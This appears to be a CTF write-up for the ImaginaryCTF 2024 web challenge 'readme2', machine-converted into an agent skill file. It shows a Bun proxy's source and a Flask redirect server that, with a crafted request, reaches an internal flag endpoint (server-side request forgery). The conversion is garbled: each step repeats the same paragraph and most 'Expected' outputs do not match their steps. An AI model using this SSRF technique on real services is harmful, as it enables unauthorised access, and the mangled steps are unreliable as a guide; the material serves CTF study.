---
id: challenge-readme2-28195f
name: readme2
description: Solved by: @siunam Contributor: @colonneil, @obeidat. 56 solves / 249 points Author: @maple3142 Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [readme2, general, imaginaryctf 2024]
tools: [python, file]
artifacts: [.txt, .gz]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-a5abf87aa1a1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# readme2

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-a5abf87aa1a1.json` (`TECH-2B0E2494717D5CC8`)
**Source validation:** `imported`

## When to use

- readme2
- general
- ImaginaryCTF 2024

## Steps

### 1. Enumeration

Index page: Hmm... It just respond us with Hello, World! in plaintext. Let's take a look at this web application by reviewing its source code! In this challenge, we can download a file: Turns out, this web application is really simple. In app.js, it uses Bun to serve 2 HTTP servers, where port 3000 is internal and port 4000 is external: Let's break it down! First off, what's our goal? Where's the flag? If we take a look at the port 3000 internal web server, if the request's path name starts with

```bash
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:21:19(HKT)]
└> file readme2.tar.gz
readme2.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 10240
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:21:21(HKT)]
└> tar xvzf readme2.tar.gz
app.js
Dockerfile
```

**Expected:** Bun.serve({ async fetch(req) { if (req.url.includes('flag')) return new Response('Nope', { status: 403 }) const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag')) if (headerContainsFlag) return new Response('Nope', { status: 403 }) [...] }, port: 4000 // only this port are exposed to the public }) ... Bun.serve({ async fetch(req) { [...] const url = new URL(req.url) if (url.href.includes('flag')) return new Response('Nope', { status: 403 })

### 2. Enumeration (command 2)

Index page: Hmm... It just respond us with Hello, World! in plaintext. Let's take a look at this web application by reviewing its source code! In this challenge, we can download a file: Turns out, this web application is really simple. In app.js, it uses Bun to serve 2 HTTP servers, where port 3000 is internal and port 4000 is external: Let's break it down! First off, what's our goal? Where's the flag? If we take a look at the port 3000 internal web server, if the request's path name starts with

```bash
const flag = process.env.FLAG || '<REDACTED_FLAG>'

Bun.serve({
    async fetch(req) {
        const url = new URL(req.url)
        if (url.pathname === '/') return new Response('Hello, World!')
        if (url.pathname.startsWith('/flag.txt')) return new Response(flag)
        return new Response(`404 Not Found: ${url.pathname}`, { status: 404 })
    },
    port: 3000
})
Bun.serve({
    async fetch(req) {
        if (req.url.includes('flag')) return new Response('Nope', { status: 403 })
        const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag'))
        if (headerContainsFlag) return new Response('Nope', { status: 403 })
        const url = new URL(req.url)
        if (url.href.includes('flag')) return new Response('Nope', { status: 403 })
        return fetch(new URL(url.pathname + url.search, 'http://localhost:3000/'), {
            method: req.method,
            headers: req.headers,
            body: req.body
        })
    },
    port: 4000 // only this port are exposed to the public
})
```

**Expected:** Bun.serve({ async fetch(req) { if (req.url.includes('flag')) return new Response('Nope', { status: 403 }) const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag')) if (headerContainsFlag) return new Response('Nope', { status: 403 }) [...] }, port: 4000 // only this port are exposed to the public }) ... Bun.serve({ async fetch(req) { [...] const url = new URL(req.url) if (url.href.includes('flag')) return new Response('Nope', { status: 403 })

### 3. Enumeration (command 3)

Index page: Hmm... It just respond us with Hello, World! in plaintext. Let's take a look at this web application by reviewing its source code! In this challenge, we can download a file: Turns out, this web application is really simple. In app.js, it uses Bun to serve 2 HTTP servers, where port 3000 is internal and port 4000 is external: Let's break it down! First off, what's our goal? Where's the flag? If we take a look at the port 3000 internal web server, if the request's path name starts with

```bash
const flag = process.env.FLAG || '<REDACTED_FLAG>'

Bun.serve({
    async fetch(req) {
        const url = new URL(req.url)
        if (url.pathname === '/') return new Response('Hello, World!')
        if (url.pathname.startsWith('/flag.txt')) return new Response(flag)
        return new Response(`404 Not Found: ${url.pathname}`, { status: 404 })
    },
    port: 3000
})
```

**Expected:** Bun.serve({ async fetch(req) { if (req.url.includes('flag')) return new Response('Nope', { status: 403 }) const headerContainsFlag = [...req.headers.entries()].some(([k, v]) => k.includes('flag') || v.includes('flag')) if (headerContainsFlag) return new Response('Nope', { status: 403 }) [...] }, port: 4000 // only this port are exposed to the public }) ... Bun.serve({ async fetch(req) { [...] const url = new URL(req.url) if (url.href.includes('flag')) return new Response('Nope', { status: 403 })

### 4. Exploitation

With the above information, we can host a web application that redirects a request to http://localhost:3000/flag.txt! Note: The localhost:3000 is because we want to redirect the fetch request to the internal web server. To do so, we can write a simple Python Flask web application: Then, send the following request to the external web server: Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
from flask import Flask, redirect

app = Flask(__name__)

@app.route('/redirect')
def redirectRequest():
    return redirect('http://localhost:3000/flag.txt')

if __name__ == '__main__':
    app.run('0.0.0.0', port=8000, debug=True)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:55:40(HKT)] └> python3 solve.py * Serving Flask app 'solve' * Debug mode: on WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead. * Running on all addresses (0.0.0.0) * Running on http://127.0.0.1:8000 * Running on http://{target_ip}:8000 [...]

### 5. Exploitation (command 2)

With the above information, we can host a web application that redirects a request to http://localhost:3000/flag.txt! Note: The localhost:3000 is because we want to redirect the fetch request to the internal web server. To do so, we can write a simple Python Flask web application: Then, send the following request to the external web server: Flag: <REDACTED_FLAG> Documented artifact: GET //{target_ip}:8000/redirect HTTP/1.1

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:55:40(HKT)] └> python3 solve.py * Serving Flask app 'solve' * Debug mode: on WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead. * Running on all addresses (0.0.0.0) * Running on http://127.0.0.1:8000 * Running on http://{target_ip}:8000 [...]

### 6. Exploitation (command 3)

With the above information, we can host a web application that redirects a request to http://localhost:3000/flag.txt! Note: The localhost:3000 is because we want to redirect the fetch request to the internal web server. To do so, we can write a simple Python Flask web application: Then, send the following request to the external web server: Flag: <REDACTED_FLAG>

```bash
{target_ip} - - [23/Jul/2024 13:56:42] "GET /redirect HTTP/1.1" 302 -
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/readme2)-[2024.07.23|13:55:40(HKT)] └> python3 solve.py * Serving Flask app 'solve' * Debug mode: on WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead. * Running on all addresses (0.0.0.0) * Running on http://127.0.0.1:8000 * Running on http://{target_ip}:8000 [...]

## Placeholders to review

`HKT`, `REDACTED_FLAG`, `GET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
